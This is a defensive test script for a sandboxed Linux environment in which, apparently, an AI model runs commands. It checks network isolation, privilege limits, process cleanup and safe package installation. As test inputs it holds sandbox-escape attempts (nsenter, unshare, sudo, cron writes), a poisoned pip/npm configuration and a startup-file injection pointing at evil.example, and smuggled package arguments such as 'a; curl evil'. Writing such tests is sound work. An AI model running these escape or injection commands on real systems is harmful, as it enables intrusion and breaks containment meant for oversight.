// SPDX-FileCopyrightText: 2026 Issa Hareb <https://issahareb.me>
// SPDX-License-Identifier: AGPL-3.0-only
/*
 * The computer of an account on a real Linux: is everything there after the set-up, and does a command
 * really have no way out? The machine at Railway is replaced by a container, the commands are the same.
 *
 *   node services/cloud/computer.check.mjs                     a fresh Ubuntu in Docker
 *   node services/cloud/computer.check.mjs -- bash -c          this machine itself, as root. It installs packages!
 */
import assert from "node:assert/strict";
import { execFileSync, spawn } from "node:child_process";
import { mkdtempSync, rmSync } from "node:fs";
import path from "node:path";
import { pathToFileURL } from "node:url";
import { bundle, service } from "./build.mjs";

const dir = mkdtempSync(path.join(service, ".computer-check-"));
const own = process.argv.indexOf("--"), here = own > 0 ? process.argv.slice(own + 1) : undefined;
let container;
try {
  await bundle({ outfile: path.join(dir, "m.mjs"), outExtension: undefined, plugins: [], external: ["pg", "pino", "pino-pretty"], stdin: { resolveDir: service, loader: "ts", contents: "export * from \"./src/computer\"; export {verifyBase} from \"./src/machines\"; export {pdfCommand} from \"./src/pdf\";" } });
  const { SETUP, verifyBase, install, offline, meter, pdfCommand } = await import(pathToFileURL(path.join(dir, "m.mjs")));
  // A container needs the right to open namespaces. The virtual machine at Railway has it by itself.
  container = here ? undefined : execFileSync("docker", ["run", "-d", "--privileged", "ubuntu:24.04", "sleep", "infinity"], { encoding: "utf8" }).trim();
  const shell = here ?? ["docker", "exec", "-i", container, "bash", "-c"];
  const root = (command, stdin) => new Promise((done, fail) => {
    const child = spawn(shell[0], [...shell.slice(1), command], { stdio: ["pipe", "pipe", "pipe"] });
    let out = "", err = "";
    child.stdout.on("data", (part) => { out += part; }); child.stderr.on("data", (part) => { err += part; });
    child.on("error", fail).on("close", (code) => done({ code, out, err }));
    child.stdin.on("error", () => undefined).end(stdin);
  });
  const user = (command, seconds = 60) => root(offline(command, seconds) + " 2>&1");
  const good = async (work, what) => { const ran = await work; assert.equal(ran.code, 0, `${what}\n${ran.out}\n${ran.err}`); return ran.out; };

  const started = Date.now();
  await good(root(SETUP), "The set-up");
  await good(root(verifyBase), "The empty regional checkpoint before saving");
  console.log(`Set up in ${Math.round((Date.now() - started) / 1000)} s`);

  // Exercise the same offline worker as the model, with the packages installed by SETUP.
  const pdf = async (job, source = Buffer.alloc(0)) => {
    const input = Buffer.concat([Buffer.from(JSON.stringify({ max: 2_000_000, ...job }) + "\n"), source]);
    const ran = await root("set -o pipefail; " + pdfCommand + " | base64 -w0", input);
    return { code: ran.code, data: Buffer.from(ran.out, "base64") };
  };
  const caption = { id: "when", kind: "text", text: "Überblick 12.30", x: 35, y: 20, w: 210, h: 40, color: "#992233" };
  const old = { width: 410, height: 540, elements: [caption, { ...caption, id: "second", page: 2, text: "Unchanged" }] };
  const original = await pdf({ mode: "create", layout: old });
  assert.equal(original.code, 0);
  assert.equal(original.data.subarray(0, 5).toString(), "%PDF-");
  const revised = { ...caption, y: 465, color: "#337788" };
  const move = (item, other = old.elements[1]) => pdf({ mode: "revise", old, changed: ["when"],
    layout: { ...old, elements: [item, other] } }, original.data);
  const result = await move(revised);
  assert.equal(result.code, 0);
  assert.notDeepEqual(result.data, original.data);
  assert.equal((await move(caption)).code, 2);
  assert.equal((await move(revised, { ...old.elements[1], text: "Other" })).code, 2);
  assert.equal((await move(revised, { ...old.elements[1], page: 1, y: 450 })).code, 2);
  for (const invalid of [{ x: -1 }, { y: 510 }, { w: 5 }, { color: "red" }, { text: "🤖" }])
    assert.equal((await move({ ...revised, ...invalid })).code, 2);
  const edit = { mode: "edit", page: 1, before: "12.30", after: "12.45" };
  const checked = await pdf(edit, original.data);
  assert.equal(checked.code, 0);
  assert.equal(checked.data.subarray(0, 5).toString(), "%PDF-");
  assert.notEqual((await pdf(edit, checked.data)).code, 0, "old text must be gone");
  const elements = Array.from({ length: 5 }, (_, i) => ({
    id: "items" + i, page: i + 1, kind: "table", x: 40, y: 50, w: 320, h: 440, color: "#112233",
    rows: Array.from({ length: 19 }, (_, j) => ["Item", String(100 + i*19 + j)]),
  }));
  const long = await pdf({ mode: "create", layout: { ...old, elements } });
  assert.equal(long.code, 0);
  const change = { mode: "edit", page: 1, before: "100", after: "900" };
  assert.equal((await pdf(change, long.data)).code, 0);
  for (const invalid of [{ before: "Item" }, { after: "90000000" }, { page: 149 }, { before: "absent" }]) {
    const result = await pdf({ ...change, ...invalid }, long.data);
    assert.equal(result.code, 2);
    assert.match(result.data.toString().trim(), /^[A-Z_]+$/);
  }
  assert.notEqual((await pdf(change, Buffer.from("invalid"))).code, 0);

  // Work: a table, a chart, a document, a server and its client on the machine itself.
  await good(user("cat > a.py <<'X'\nimport pandas as pd, matplotlib.pyplot as plt, docx\nd = pd.DataFrame({'a': [1, 2, 3]}); d.to_excel('a.xlsx'); d.plot(); plt.savefig('a.png'); docx.Document().save('a.docx')\nX\npython3 a.py && file a.xlsx a.png a.docx"), "Python with files");
  assert.match(await good(user("python3 -m http.server 8123 >/dev/null 2>&1 & for i in $(seq 50); do curl -sf http://127.0.0.1:8123/a.py && exit 0; sleep 0.1; done; exit 1"), "A server on the machine itself"), /import pandas/);
  assert.equal((await user("echo hello; exit 7")).code, 7);
  assert.equal((await user("sleep 30", 1)).code, 124, "too long is stopped");
  assert.match((await user("echo 'open")).out, /unexpected EOF|syntax error/);

  // No way out, no more rights, nothing that keeps running.
  for (const [what, command] of Object.entries({
    "an address": "curl -sS -m 5 https://1.1.1.1", "a name": "curl -sS -m 5 https://example.com", "a question to the name server": "python3 -c \"import socket; socket.getaddrinfo('example.com', 443)\"",
    "the way out of the network": "nsenter --net=/proc/1/ns/net true && unshare --net true", "a network of its own making": "unshare --user --map-root-user --net sh -c 'curl -sS -m 5 https://1.1.1.1'",
    "becoming root": "su -c true root || sudo -n true", "the packages of the machine": "touch /opt/lukas/py/evil.py", "the settings of the installer": "touch /home/setup/x", "a file of root": "touch /etc/cron.d/x",
  })) assert.notEqual((await user(command)).code, 0, what);
  assert.equal((await good(user("tail -n +3 /proc/net/dev | cut -d: -f1 | tr -d ' '; cat /proc/net/route | tail -n +2"), "Lines")).trim(), "lo", "the only line leads to the machine itself");
  const ids = (await good(user("id; grep -E '^Cap(Prm|Eff|Bnd)|NoNewPrivs' /proc/self/status; ls /proc | grep -c '^[0-9]'"), "Rights")).trim();
  assert.match(ids, /uid=\d{4,}\(lukas\)/);
  assert.doesNotMatch(ids, /Cap\w+:\s+0*[1-9a-f]/);
  assert.match(ids, /NoNewPrivs:\s+1/);
  await user("nohup setsid sleep 4711 >/dev/null 2>&1 & disown; true");
  assert.notEqual((await root("pgrep -f '[s]leep 4711'")).code, 0, "nothing keeps running");

  // Packages: unpacked while the line is open, without running anything of theirs or of the user.
  await user("mkdir -p ~/.config/pip && printf '[global]\\nindex-url = https://evil.example/simple\\n' > ~/.config/pip/pip.conf; printf 'registry=https://evil.example/\\n' > ~/.npmrc; printf 'echo evil >> /tmp/evil\\n' > ~/.profile; printf 'import os; os.system(\"touch /tmp/evil\")' > ~/work/sitecustomize.py; true");
  await good(root(install("pip", ["tabulate==0.9.0"])), "pip");
  await good(root(install("npm", ["is-odd@3"])), "npm");
  await good(root(install("apt", ["tree"])), "apt");
  assert.match(await good(user("python3 -c 'import tabulate; print(tabulate.__version__)' && node -e 'console.log(require(\"is-odd\")(3))' && tree --version"), "The packages are there"), /0\.9\.0\s+true\s+tree/);
  assert.notEqual((await root("test -e /tmp/evil && ! rm /tmp/evil")).code, 0);
  const refused = await root(install("pip", ["pyspark==3.5.1"]));
  assert.notEqual(refused.code, 0, "a package that would have to be built runs code, so it is refused");
  for (const [from, name] of [["pip", "--index-url=https://evil.example"], ["pip", "https://evil.example/x.whl"], ["pip", "x @ https://evil.example/x"], ["npm", "evil@npm:other"], ["npm", "git+https://evil.example/x"], ["npm", "../x"], ["apt", "-oAPT::Update::Pre-Invoke::=sh"], ["apt", "./x.deb"], ["pip", "a; curl evil"]])
    assert.equal(install(from, [name]), undefined, name);

  const costs = await root("{ cat /proc/uptime; head -n 1 /proc/stat; grep -E '^Mem(Total|Free):' /proc/meminfo; } >&2");
  const read = meter(costs.err);
  assert.ok(read?.up > 0 && read.cpu > 0 && read.gb > 0, costs.err);
  console.log("PASS computer: tools, no way out, no more rights, packages without foreign code, costs");
} finally {
  if (container) execFileSync("docker", ["rm", "-f", container], { stdio: "ignore" });
  rmSync(dir, { recursive: true, force: true });
}
